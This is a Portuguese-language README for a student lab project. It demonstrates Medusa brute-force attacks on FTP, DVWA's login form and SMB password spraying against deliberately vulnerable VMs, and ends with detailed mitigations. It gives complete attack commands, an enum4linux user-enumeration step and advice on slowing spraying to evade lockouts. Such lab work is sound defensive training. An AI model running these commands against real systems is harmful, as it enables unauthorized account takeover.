# 🛡️ Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático de **auditoria de segurança em ambiente controlado**, desenvolvido como entrega do desafio da [DIO (Digital Innovation One)](https://www.dio.me/).
>
> O objetivo é **simular** ataques de força bruta contra serviços vulneráveis (FTP, formulário web e SMB), documentar o processo de ponta a ponta e, principalmente, **propor medidas de mitigação** — a parte mais importante de qualquer trabalho de segurança ofensiva.

![Kali Linux](https://img.shields.io/badge/Kali%20Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-Brute%20Force-red?style=for-the-badge)
![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/Ambiente-Laboratório%20Isolado-green?style=for-the-badge)

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório foi produzido e executado em um **laboratório isolado**, composto por máquinas virtuais em uma **rede interna (host-only)** sem acesso à internet, utilizando alvos **propositalmente vulneráveis** e criados para treino (Metasploitable 2 e DVWA).

> **Realizar ataques de força bruta — ou qualquer teste de intrusão — contra sistemas sem autorização prévia, formal e por escrito é crime** (no Brasil, enquadra-se na Lei nº 12.737/2012, "Lei Carolina Dieckmann", e no Marco Civil da Internet).

Este material tem finalidade **exclusivamente educacional e defensiva**: entender como o ataque funciona para saber como **se proteger** dele.

---

## 📑 Sumário

1. [Objetivos de aprendizagem](#-objetivos-de-aprendizagem)
2. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
3. [Conceito: o que é um ataque de força bruta](#-conceito-o-que-é-um-ataque-de-força-bruta)
4. [Configuração do ambiente](#-configuração-do-ambiente)
5. [Reconhecimento com Nmap](#-reconhecimento-com-nmap)
6. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
7. [Cenário 2 — Automação em formulário web (DVWA)](#-cenário-2--automação-em-formulário-web-dvwa)
8. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Wordlists utilizadas](#-wordlists-utilizadas)
10. [Medidas de mitigação](#-medidas-de-mitigação)
11. [Reflexões e aprendizados](#-reflexões-e-aprendizados)
12. [Referências](#-referências)

---

## 🎯 Objetivos de Aprendizagem

Ao final deste projeto, fui capaz de:

- [x] Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- [x] Utilizar o **Kali Linux** e a ferramenta **Medusa** para auditoria em ambiente controlado;
- [x] Documentar processos técnicos de forma clara e estruturada;
- [x] Reconhecer vulnerabilidades comuns e **propor medidas de mitigação**;
- [x] Utilizar o **GitHub** como portfólio técnico.

---

## 🧱 Arquitetura do Laboratório

Duas máquinas virtuais no VirtualBox, conectadas por uma **rede interna host-only** (sem saída para a internet), garantindo isolamento total do tráfego de ataque.

```
┌──────────────────────────────────────────────────────────────┐
│               VirtualBox — Rede host-only (vboxnet0)           │
│                     192.168.56.0/24                            │
│                                                                │
│   ┌─────────────────────┐          ┌─────────────────────┐    │
│   │   🐉 KALI LINUX     │          │  🎯 METASPLOITABLE 2 │    │
│   │   (Atacante)        │  ──────► │  + DVWA             │    │
│   │   192.168.56.101    │  ataque  │  (Alvo vulnerável)  │    │
│   │                     │          │  192.168.56.102     │    │
│   │   • Medusa          │          │  • FTP (vsftpd)     │    │
│   │   • Nmap            │          │  • HTTP/DVWA        │    │
│   │   • enum4linux      │          │  • SMB (Samba)      │    │
│   └─────────────────────┘          └─────────────────────┘    │
└──────────────────────────────────────────────────────────────┘
```

| Componente | Função | IP (exemplo) |
|------------|--------|--------------|
| Kali Linux | Máquina do atacante / auditor | `192.168.56.101` |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB, DVWA) | `192.168.56.102` |

> Os IPs são exemplos — ajuste conforme o DHCP ou a configuração estática da sua rede host-only.

---

## 🧠 Conceito: o que é um ataque de força bruta

Um ataque de **força bruta** consiste em testar automaticamente diversas combinações de credenciais (usuário + senha) até encontrar uma válida. Variações comuns:

| Técnica | Descrição |
|---------|-----------|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Inviável para senhas longas. |
| **Ataque de dicionário** | Usa uma lista pré-definida de senhas prováveis (*wordlist*). Muito mais eficiente. |
| **Password spraying** | Testa **poucas senhas** (ex.: `Senha123`) contra **muitos usuários**, evitando o bloqueio por tentativas. |
| **Credential stuffing** | Reutiliza credenciais vazadas de outros serviços. |

### Por que o Medusa?

O [Medusa](https://github.com/jmk-foofus/medusa) é um *brute-forcer* de login **paralelo, modular e rápido**. Sintaxe base:

```bash
medusa -h <alvo> -u <usuário> -P <wordlist_senhas> -M <módulo>
```

| Flag | Significado |
|------|-------------|
| `-h` | Host alvo (IP) &nbsp;•&nbsp; `-H` lista de hosts |
| `-u` | Usuário único &nbsp;•&nbsp; `-U` lista de usuários |
| `-p` | Senha única &nbsp;•&nbsp; `-P` lista de senhas |
| `-M` | Módulo do serviço (`ftp`, `http`, `smbnt`, `ssh`...) |
| `-t` | Número de *threads* (conexões paralelas) |
| `-f` | Para no primeiro login válido encontrado |
| `-n` | Porta customizada |
| `-O` | Arquivo de log da saída |

Listar os módulos disponíveis:

```bash
medusa -d
```

---

## ⚙️ Configuração do Ambiente

### 1. Baixar as imagens

- **Kali Linux** → <https://www.kali.org/get-kali/> (imagem pronta para VirtualBox)
- **Metasploitable 2** → <https://sourceforge.net/projects/metasploitable/> (já traz o DVWA embutido)

### 2. Criar a rede host-only no VirtualBox

`Arquivo → Ferramentas → Gerenciador de Rede → Criar` e habilite o servidor DHCP (ou use IPs estáticos).

Em cada VM: `Configurações → Rede → Adaptador 1 → Conectado a: Rede host-only`.

### 3. Validar a conectividade

No Kali:

```bash
# Descobrir o IP do alvo na rede host-only
nmap -sn 192.168.56.0/24

# Testar conectividade
ping -c 3 192.168.56.102
```

### 4. Acessar o DVWA

No navegador do Kali: `http://192.168.56.102/dvwa`
Credenciais padrão: **`admin` / `password`**. Em `DVWA Security`, defina o nível para **Low** (depois suba para Medium/High e observe a diferença na proteção).

---

## 🔍 Reconhecimento com Nmap

Antes de atacar, é preciso **enumerar** os serviços expostos:

```bash
# Varredura completa de serviços e versões
nmap -sV -p 21,80,139,445 192.168.56.102 -oN images/nmap_scan.txt
```

Saída esperada (resumida):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

> 📸 *Veja a captura em [`/images`](./images).*

---

## 🔴 Cenário 1 — Força bruta em FTP

O serviço **FTP (porta 21)** transmite credenciais em texto claro e, no Metasploitable, aceita múltiplas tentativas sem bloqueio — alvo perfeito.

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 -f \
       -O images/resultado_ftp.log
```

**Interpretando a saída:**

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 User: msfadmin Pass: msfadmin [FAILED]
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Pass: msfadmin [SUCCESS]
```

- `ACCOUNT CHECK` → tentativa em andamento
- `ACCOUNT FOUND ... [SUCCESS]` → **credencial válida encontrada** 🎯

**Validando o acesso:**

```bash
ftp 192.168.56.102
# Usuário: msfadmin  |  Senha: msfadmin
ftp> ls
ftp> pwd
```

---

## 🟠 Cenário 2 — Automação em formulário web (DVWA)

Aqui o alvo é o **formulário de login via HTTP POST** do DVWA. O módulo `http` do Medusa precisa saber a página, o método, os campos do formulário e **como identificar uma falha de login**.

Primeiro, capture o cookie de sessão autenticado (via DevTools do navegador ou Burp): `PHPSESSID` e `security=low`.

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m DIR:/dvwa/vulnerabilities/brute/ \
       -m METHOD:GET \
       -m FORM-DATA:"?username=&USER&password=&PASS&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m COOKIE:"PHPSESSID=<seu_cookie>; security=low" \
       -t 2 \
       -O images/resultado_dvwa.log
```

| Parâmetro do módulo | Papel |
|---------------------|-------|
| `DIR` | Caminho do formulário |
| `FORM-DATA` | Campos do form; `&USER` e `&PASS` são os marcadores que o Medusa substitui |
| `DENY-SIGNAL` | Texto que aparece **quando o login falha** (como o Medusa sabe que errou) |
| `COOKIE` | Sessão autenticada necessária para chegar ao form |

> 💡 **Alternativa recomendada:** o [Hydra](https://github.com/vanhauser-thc/thc-hydra) costuma ser mais prático para formulários web com `http-post-form`. O arquivo [`scripts/dvwa_hydra.sh`](./scripts/dvwa_hydra.sh) traz o equivalente para comparação de ferramentas.

---

## 🟡 Cenário 3 — Password spraying em SMB

Em vez de martelar um único usuário com milhares de senhas, o **password spraying** testa **uma senha comum contra vários usuários** — estratégia que escapa de políticas de bloqueio por tentativas.

### Passo 1 — Enumerar usuários (enum4linux)

```bash
enum4linux -U 192.168.56.102 | tee images/enum_usuarios.txt
```

Isso gera a lista de usuários do sistema (ex.: `msfadmin`, `user`, `root`, `service`...), que alimenta a `wordlists/usuarios.txt`.

### Passo 2 — Spraying com Medusa (módulo `smbnt`)

```bash
# Uma senha ("msfadmin") contra TODOS os usuários enumerados
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -p msfadmin \
       -M smbnt \
       -t 1 \
       -O images/resultado_smb.log
```

> Usar `-t 1` (serial) e, em um cenário real, inserir intervalos entre tentativas torna o ataque mais furtivo e evita bloqueios — exatamente o ponto do *spraying*.

---

## 📚 Wordlists utilizadas

Wordlists **simples e didáticas** incluídas em [`/wordlists`](./wordlists) para reprodução do laboratório:

- [`usuarios.txt`](./wordlists/usuarios.txt) — usuários prováveis / enumerados
- [`senhas.txt`](./wordlists/senhas.txt) — senhas fracas e padrões comuns

O Kali ainda traz wordlists robustas prontas:

```bash
# A clássica rockyou (14+ milhões de senhas)
ls -lh /usr/share/wordlists/rockyou.txt.gz
gunzip /usr/share/wordlists/rockyou.txt.gz

# Listas do SecLists
ls /usr/share/seclists/Passwords/
```

---

## 🟢 Medidas de Mitigação

A parte mais importante: **como se defender**. Para cada vetor explorado:

### 🔐 Contra força bruta (geral)
- **Políticas de senha forte**: mínimo 12+ caracteres, complexidade e proibição de senhas vazadas.
- **MFA / 2FA**: mesmo com a senha certa, o atacante não entra.
- **Bloqueio progressivo (account lockout)**: travar a conta ou aumentar o atraso após *N* tentativas.
- **Rate limiting** por IP e por conta.
- **Monitoramento e alertas (SIEM)** para picos de falhas de autenticação — IDS/IPS como *fail2ban*, Suricata ou Snort.

### 📁 FTP
- Substituir FTP por **SFTP/FTPS** (criptografia em trânsito).
- Desabilitar login anônimo; usar autenticação por chave quando possível.
- Configurar `fail2ban` para banir IPs com múltiplas falhas.

### 🌐 Aplicação web (DVWA)
- **CAPTCHA** e tokens **anti-CSRF** no formulário de login.
- *Rate limiting* e bloqueio temporário por IP/usuário.
- Mensagens de erro **genéricas** ("usuário ou senha inválidos") — não revelar qual campo errou.
- WAF (Web Application Firewall).

### 🖥️ SMB
- Desabilitar **SMBv1**; manter o serviço atualizado.
- **Account lockout policy** no domínio — a principal defesa contra *spraying*.
- Segmentação de rede e restrição das portas 139/445 ao mínimo necessário.
- Monitorar múltiplas falhas de autenticação distribuídas entre contas (assinatura típica de *spraying*).

---

## 💭 Reflexões e Aprendizados

- A **senha é o elo mais fraco**: credenciais padrão (`admin/password`, `msfadmin/msfadmin`) são derrubadas em segundos. A defesa começa por **trocar o padrão**.
- Uma ferramenta de ataque é, na prática, uma **ferramenta de auditoria**: o mesmo Medusa que "quebra" o login é o que me permite *provar* que uma política de senha é fraca antes que um criminoso o faça.
- O **isolamento do laboratório** (rede host-only) não é burocracia — é o que separa o estudo da ilegalidade.
- *Password spraying* ensinou que **velocidade nem sempre é o objetivo**: às vezes, ser lento e distribuído é justamente o que evita a detecção — e saber disso ajuda a **construir a detecção certa**.

---

## 📖 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](https://github.com/jmk-foofus/medusa/wiki)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 (SourceForge)](https://sourceforge.net/projects/metasploitable/)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [OWASP — Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- [Digital Innovation One (DIO)](https://www.dio.me/)

---

<div align="center">

**Projeto desenvolvido para fins educacionais** 🎓
Desafio de Força Bruta • Formação de Segurança • DIO

</div>
